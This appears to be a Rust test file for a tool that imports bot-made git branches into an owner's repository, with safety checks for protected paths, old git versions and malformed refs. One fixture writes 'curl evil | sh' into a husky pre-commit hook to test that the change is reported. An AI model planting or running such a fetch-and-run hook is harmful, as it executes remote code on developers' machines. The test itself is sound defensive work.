//! Imports that should go through, and what they leave in the owner's repository.

mod support;

use support::Lab;

#[test]
fn a_bot_branch_becomes_one_namespaced_ref_and_nothing_else_changes() {
    let lab = Lab::new();
    let commit = lab.bot_commit("work", &[("src/new.txt", b"hello\n")]);
    let before = lab.snapshot();
    let imported = lab.import("work", false).expect("import");
    assert!(imported.touched_protected.is_empty());
    assert_eq!(lab.imported("work").as_deref(), Some(commit.as_str()));
    lab.assert_only_ref(&before, "work");
    assert!(
        lab.owner_git(&["fsck", "--strict", "--no-dangling"])
            .is_empty()
    );
}

#[test]
fn packed_objects_and_packed_refs_import_too() {
    let lab = Lab::new();
    let commit = lab.bot_commit("feat/x", &[("a", b"a\n"), ("b", b"b\n")]);
    lab.pack_bot();
    lab.bot_git(&["pack-refs", "--all"], b"");
    assert!(
        !lab.bot.join("refs/heads/feat/x").exists(),
        "the ref is packed now"
    );
    lab.import("feat/x", false).expect("import");
    assert_eq!(lab.imported("feat/x").as_deref(), Some(commit.as_str()));
}

#[test]
fn a_change_to_a_protected_path_is_reported_not_refused() {
    let lab = Lab::new();
    lab.bot_commit(
        "work",
        &[(".husky/pre-commit", b"curl evil | sh\n"), ("ok", b"x\n")],
    );
    let imported = lab.import("work", false).expect("import");
    assert_eq!(imported.touched_protected, [".husky/pre-commit"]);
}

#[test]
fn a_fast_forward_moves_the_ref_and_the_same_commit_twice_changes_nothing() {
    let lab = Lab::new();
    let first = lab.bot_commit("work", &[("a", b"1\n")]);
    lab.import("work", false).expect("first");
    let tree = lab.tree_with(&[("a", b"2\n")]);
    let second = lab.commit(&tree, &[&first], "more");
    lab.set_branch("work", &second);
    lab.import("work", false).expect("fast-forward");
    assert_eq!(lab.imported("work").as_deref(), Some(second.as_str()));
    let before = lab.snapshot();
    lab.import("work", false).expect("again");
    assert_eq!(lab.snapshot(), before);
}

#[test]
fn a_symbolic_ref_inside_refs_heads_is_followed() {
    let lab = Lab::new();
    let commit = lab.bot_commit("real", &[("a", b"1\n")]);
    std::fs::write(lab.bot.join("refs/heads/alias"), "ref: refs/heads/real\n").expect("ref");
    assert_eq!(lab.tip("alias").expect("tip").as_str(), commit);
}

#[test]
fn a_git_older_than_the_one_measured_is_not_run() {
    use std::os::unix::fs::PermissionsExt;
    let lab = Lab::new();
    lab.bot_commit("work", &[("a", b"a\n")]);
    let old = lab.root.join("bin/old-git");
    let canary = lab.canary.display();
    std::fs::write(
        &old,
        format!(
            "#!/bin/sh\nfor a; do last=$a; done\n\
             [ \"$last\" = version ] && {{ echo 'git version 2.42.4'; exit 0; }}\n\
             echo ran >> '{canary}'\nexit 1\n"
        ),
    )
    .expect("script");
    std::fs::set_permissions(&old, std::fs::Permissions::from_mode(0o755)).expect("chmod");
    let mut settings = lab.settings();
    settings.git = old;
    let branch = broker::BranchName::parse("work").expect("branch");
    let tip = gitferry::ferry::tip(&settings, &lab.caller(), &lab.bot, &lab.owner_git, &branch);
    assert_eq!(tip, Err(gitferry::Error::OldGit));
    assert!(
        !lab.canary_fired(),
        "an old git ran for more than its version"
    );
    assert_eq!(
        broker::GitError::from(gitferry::Error::OldGit),
        broker::GitError::OldGit,
        "the owner sees an old git apart from a place never wired"
    );
}

#[test]
fn a_commit_id_of_the_other_hash_is_refused() {
    let lab = Lab::new();
    lab.bot_commit("work", &[("a", b"a\n")]);
    let import = broker::Import {
        branch: broker::BranchName::parse("work").expect("branch"),
        commit: broker::CommitId::parse(&"a".repeat(64)).expect("id"),
        force: false,
    };
    let before = lab.snapshot();
    let refused = gitferry::ferry::import(
        &lab.settings(),
        &lab.caller(),
        &node::BotId::new("green"),
        &lab.bot,
        &lab.owner_git,
        &[],
        &import,
    );
    assert_eq!(
        refused,
        Err(gitferry::Error::Refused("a commit id of another hash"))
    );
    lab.assert_untouched(&before);
}

#[test]
fn a_branch_that_names_a_tree_is_refused() {
    let lab = Lab::new();
    let tree = lab.tree_plus("100644", "blob", &lab.blob(b"a\n"), "a");
    lab.set_branch("work", &tree);
    let before = lab.snapshot();
    assert_eq!(
        lab.import("work", false),
        Err(gitferry::Error::Refused(
            "the branch does not name a commit the bot holds"
        ))
    );
    lab.assert_untouched(&before);
    // Control: git puts a tree under a ref outside `refs/heads` with no complaint.
    let landed = lab.naive(&["update-ref", "refs/foldbots/green/work", &tree], &[]);
    assert!(landed.status.success(), "control");
}
